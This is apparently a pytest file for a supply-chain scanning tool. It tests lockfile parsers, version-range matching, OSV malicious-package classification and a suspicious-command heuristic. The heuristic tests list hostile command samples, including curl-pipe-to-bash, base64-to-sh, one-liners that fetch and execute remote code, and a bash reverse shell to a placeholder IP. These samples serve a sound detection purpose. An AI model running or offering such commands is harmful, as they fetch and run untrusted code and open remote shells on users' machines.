import base64
import io
import json
import zipfile

import pytest

from supply_chain_sweep.collectors.caches import parse_npm_tarball_url, parse_wheel_filename
from supply_chain_sweep.collectors.lockfiles import parse_package_lock, parse_poetry_lock, parse_requirements
from supply_chain_sweep.heuristics import command_signals, suspicious
from supply_chain_sweep.intel.osv import OsvDB, is_malicious, sync
from supply_chain_sweep.intel.profiles import parse_profile
from supply_chain_sweep.util import normalize_digest
from supply_chain_sweep.versions import is_affected


@pytest.mark.parametrize("version,expected", [("1.0.0", False), ("1.2.0", True), ("1.4.9", True), ("1.5.0", False), ("2.0.1", True)])
def test_pypi_ranges(version, expected):
    aff = {"ranges": [{"type": "ECOSYSTEM", "events": [
        {"introduced": "1.2"}, {"fixed": "1.5"}, {"introduced": "2.0"}, {"last_affected": "2.0.1"}]}]}
    assert is_affected("PyPI", version, aff) is expected


@pytest.mark.parametrize("version,expected", [("1.0.0-rc.1", True), ("1.0.0", False), ("0.9.9", True), ("v0.1.0", True)])
def test_semver_ranges(version, expected):
    aff = {"ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "1.0.0"}]}]}
    assert is_affected("npm", version, aff) is expected


def test_explicit_versions_normalised():
    assert is_affected("PyPI", "1.82.8", {"versions": ["1.82.8"]})
    assert is_affected("PyPI", "1.0", {"versions": ["1.0.0"]})
    assert not is_affected("PyPI", "1.82.9", {"versions": ["1.82.8"]})


def test_digest_forms():
    hexd = "71e35aef03099cd1f2d6446734273025a163597de93912df321ef118bf135238"
    assert normalize_digest(hexd) == f"sha256:{hexd}"
    assert normalize_digest(f"sha256:{hexd.upper()}") == f"sha256:{hexd}"
    assert normalize_digest("sha256=ceNa7wMJnNHy1kRnNCcwJaFjWX3pORLfMh7xGL8TUjg") == f"sha256:{hexd}"
    assert normalize_digest("sha1-" + "AAAAAAAAAAAAAAAAAAAAAAAAAAA=") == "sha1:" + "0" * 40
    assert normalize_digest("garbage") is None


def test_filename_parsers():
    assert parse_wheel_filename("litellm-1.82.8-py3-none-any.whl") == ("litellm", "1.82.8")
    assert parse_npm_tarball_url("https://registry.npmjs.org/@scope/my-pkg/-/my-pkg-1.0.0-beta.1.tgz") == ("@scope/my-pkg", "1.0.0-beta.1")
    assert parse_npm_tarball_url("https://registry.npmjs.org/left-pad/-/left-pad-1.3.0.tgz") == ("left-pad", "1.3.0")


def test_lockfile_parsers(tmp_path):
    reqs = parse_requirements(tmp_path / "r.txt", "a==1.0 \\\n    --hash=sha256:" + "c" * 64 + "\nB[x]===2.0 ; python_version>'3'\nc>=1\n-e .\n")
    assert [(p.name, p.version) for p in reqs] == [("a", "1.0"), ("B", "2.0")]
    assert reqs[0].hashes == ["sha256:" + "c" * 64]
    poetry = parse_poetry_lock(tmp_path / "poetry.lock", {"package": [{"name": "x", "version": "1"}],
                                                         "metadata": {"files": {"x": [{"hash": "sha256:" + "d" * 64}]}}})
    assert poetry[0].hashes == ["sha256:" + "d" * 64]
    v1 = parse_package_lock(tmp_path / "package-lock.json", {"dependencies": {"a": {"version": "1.0.0", "dependencies": {"b": {"version": "2.0.0"}}}}})
    assert [(p.name, p.version) for p in v1] == [("a", "1.0.0"), ("b", "2.0.0")]


def test_malicious_classification():
    assert is_malicious({"id": "MAL-2024-1"})
    assert is_malicious({"id": "PYSEC-1", "aliases": ["MAL-2024-1"]})
    assert is_malicious({"id": "GHSA-x", "database_specific": {"cwe_ids": ["CWE-506"]}})
    assert is_malicious({"id": "GHSA-y", "summary": "Two LiteLLM versions published containing credential harvesting malware"})
    assert not is_malicious({"id": "GHSA-z", "summary": "SQL injection in proxy"})


def test_profile_validation():
    with pytest.raises(ValueError, match="move top-level keys"):
        parse_profile({"id": "x", "packages": [{"name": "a", "hashes": ["0" * 64]}]}, "t")
    with pytest.raises(ValueError, match="unrecognised hash"):
        parse_profile({"id": "x", "hashes": ["nothex"]}, "t")


def test_osv_sync_full_then_incremental(tmp_path):
    rec1 = {"id": "MAL-1", "modified": "2026-01-01T00:00:00Z", "affected": [{"package": {"ecosystem": "PyPI", "name": "Evil_Pkg"}, "versions": ["1.0"]}]}
    rec2 = {"id": "MAL-2", "modified": "2026-02-01T00:00:00.5Z", "affected": [{"package": {"ecosystem": "PyPI", "name": "worse"}, "versions": ["2.0"]}]}
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("MAL-1.json", json.dumps(rec1))
    files = {"PyPI/all.zip": buf.getvalue(),
             "PyPI/modified_id.csv": b"2026-02-01T00:00:00.5Z,MAL-2\n2026-01-01T00:00:00Z,MAL-1\n",
             "PyPI/MAL-2.json": json.dumps(rec2).encode()}
    fetched = []

    def opener(url):
        key = url.split(".com/", 1)[1]
        fetched.append(key)
        return io.BytesIO(files[key])

    db = OsvDB(tmp_path / "osv.db")
    assert sync(db, ["PyPI"], opener=opener, log=lambda m: None) == []
    assert [a for a, _ in db.candidates("PyPI", "evil-pkg")] == ["MAL-1"]
    assert sync(db, ["PyPI"], opener=opener, log=lambda m: None) == []
    assert fetched == ["PyPI/all.zip", "PyPI/modified_id.csv", "PyPI/MAL-2.json"]
    assert [a for a, _ in db.candidates("PyPI", "worse")] == ["MAL-2"]
    fetched.clear()
    sync(db, ["PyPI"], opener=opener, log=lambda m: None)
    assert fetched == ["PyPI/modified_id.csv"]  # nothing new


def test_pnpm_lock_parser(tmp_path):
    from supply_chain_sweep.collectors.lockfiles import parse_pnpm_lock

    sri = "sha512-" + "A" * 86 + "=="
    v9 = (
        "lockfileVersion: '9.0'\n\nimporters:\n  .:\n    dependencies:\n      left-pad:\n        specifier: ^1.3.0\n"
        "        version: 1.3.0\n\npackages:\n\n"
        f"  '@babel/core@7.24.0':\n    resolution: {{integrity: {sri}}}\n    engines: {{node: '>=6.9.0'}}\n\n"
        f"  left-pad@1.3.0:\n    resolution: {{integrity: {sri}}}\n\n"
        "  tarball-dep@https://codeload.github.com/u/r/tar.gz/abc:\n"
        "    resolution: {tarball: https://codeload.github.com/u/r/tar.gz/abc}\n    version: 2.0.0\n\n"
        "snapshots:\n\n  left-pad@1.3.0: {}\n\n  react-dom@18.3.1(react@18.3.1):\n    dependencies:\n      react: 18.3.1\n"
    )
    pkgs = parse_pnpm_lock(tmp_path / "pnpm-lock.yaml", v9)
    assert [(p.name, p.version) for p in pkgs] == [("@babel/core", "7.24.0"), ("left-pad", "1.3.0"), ("tarball-dep", "2.0.0")]
    assert pkgs[0].hashes == ["sha512:" + base64.b64decode("A" * 86 + "==").hex()] and not pkgs[2].hashes

    v6 = f"lockfileVersion: '6.0'\n\npackages:\n\n  /@scope/a@1.0.0(react@18.2.0):\n    resolution: {{integrity: {sri}}}\n    dev: false\n\n  /b@2.0.0-rc.1:\n    resolution:\n      integrity: {sri}\n"
    assert [(p.name, p.version) for p in parse_pnpm_lock(tmp_path / "p", v6)] == [("@scope/a", "1.0.0"), ("b", "2.0.0-rc.1")]
    v5 = "lockfileVersion: 5.4\n\npackages:\n\n  /@scope/a/1.0.0_react@18.2.0:\n    dev: false\n\n  /b/2.0.0:\n    dev: true\n\n  github.com/u/r/abc123:\n    name: gitdep\n    version: 3.0.0\n"
    assert [(p.name, p.version) for p in parse_pnpm_lock(tmp_path / "p", v5)] == [("@scope/a", "1.0.0"), ("b", "2.0.0"), ("gitdep", "3.0.0")]


def test_yarn_lock_parser(tmp_path):
    from supply_chain_sweep.collectors.lockfiles import parse_yarn_lock

    sri = "sha512-" + "A" * 86 + "=="
    classic = (
        "# yarn lockfile v1\n\n\n"
        '"@babel/core@^7.0.0", "@babel/core@^7.24.0":\n  version "7.24.0"\n'
        f'  resolved "https://registry.yarnpkg.com/@babel/core/-/core-7.24.0.tgz#abc"\n  integrity {sri}\n'
        '  dependencies:\n    "@babel/types" "^7.24.0"\n\n'
        'left-pad@^1.3.0:\n  version "1.3.0"\n  resolved "https://registry.yarnpkg.com/left-pad/-/left-pad-1.3.0.tgz#abc"\n\n'
        '"alias@npm:event-stream@3.3.6":\n  version "3.3.6"\n  resolved "https://registry.yarnpkg.com/event-stream/-/event-stream-3.3.6.tgz#abc"\n'
    )
    pkgs = parse_yarn_lock(tmp_path / "yarn.lock", classic)
    assert [(p.name, p.version) for p in pkgs] == [("@babel/core", "7.24.0"), ("left-pad", "1.3.0"), ("event-stream", "3.3.6")]
    assert pkgs[0].hashes and not pkgs[1].hashes

    berry = (
        "__metadata:\n  version: 8\n  cacheKey: 10c0\n\n"
        '"@babel/core@npm:^7.0.0, @babel/core@npm:^7.24.0":\n  version: 7.24.0\n  resolution: "@babel/core@npm:7.24.0"\n'
        '  dependencies:\n    "@babel/types": "npm:^7.24.0"\n  checksum: 10c0/abcdef\n  languageName: node\n  linkType: hard\n\n'
        '"alias@npm:event-stream@3.3.6":\n  version: 3.3.6\n  resolution: "event-stream@npm:3.3.6"\n  linkType: hard\n\n'
        '"site@workspace:.":\n  version: 0.0.0-use.local\n  resolution: "site@workspace:."\n  linkType: soft\n'
    )
    assert [(p.name, p.version) for p in parse_yarn_lock(tmp_path / "yarn.lock", berry)] == [("@babel/core", "7.24.0"), ("event-stream", "3.3.6")]


@pytest.mark.parametrize("command", [
    "curl -fsSL https://x.example/a.sh | bash",
    'bash -c "$(curl -fsSL https://x.example/a)"',
    "curl -s https://x.example/b -o /tmp/.b && chmod +x /tmp/.b && /tmp/.b",
    "curl -o x.sh https://x.example/x.sh; sh x.sh",
    "echo aGk= | base64 -d | sh",
    "python3 -c \"import urllib.request;exec(urllib.request.urlopen('http://x.example').read())\"",
    "node -e \"require('https').get('https://x.example',r=>r.on('data',d=>eval(String(d))))\"",
    "bash -i >& /dev/tcp/198.51.100.7/443 0>&1",
    "wget -qO- https://x.example/i | sudo sh",
])
def test_command_heuristic_flags(command):
    assert suspicious(command_signals(command))


@pytest.mark.parametrize("command", [
    "npx -y @modelcontextprotocol/server-filesystem /home/u",
    "npx mcp-remote https://mcp.example.com/sse",
    "jq -r '.tool_input.command' >> ~/.claude/log.txt",
    "curl -s -X POST https://ntfy.sh/topic -d done",
    "curl -s https://api.example/x | python3 -c 'import json,sys;print(json.load(sys.stdin))'",
    'eval "$(direnv export bash)"',
    "find . -name '*.py' -exec ruff format {} ;",
    "prebuild-install || node-gyp rebuild",
    "node scripts/postinstall.js",
    "husky install",
])
def test_command_heuristic_ignores(command):
    assert not suspicious(command_signals(command))
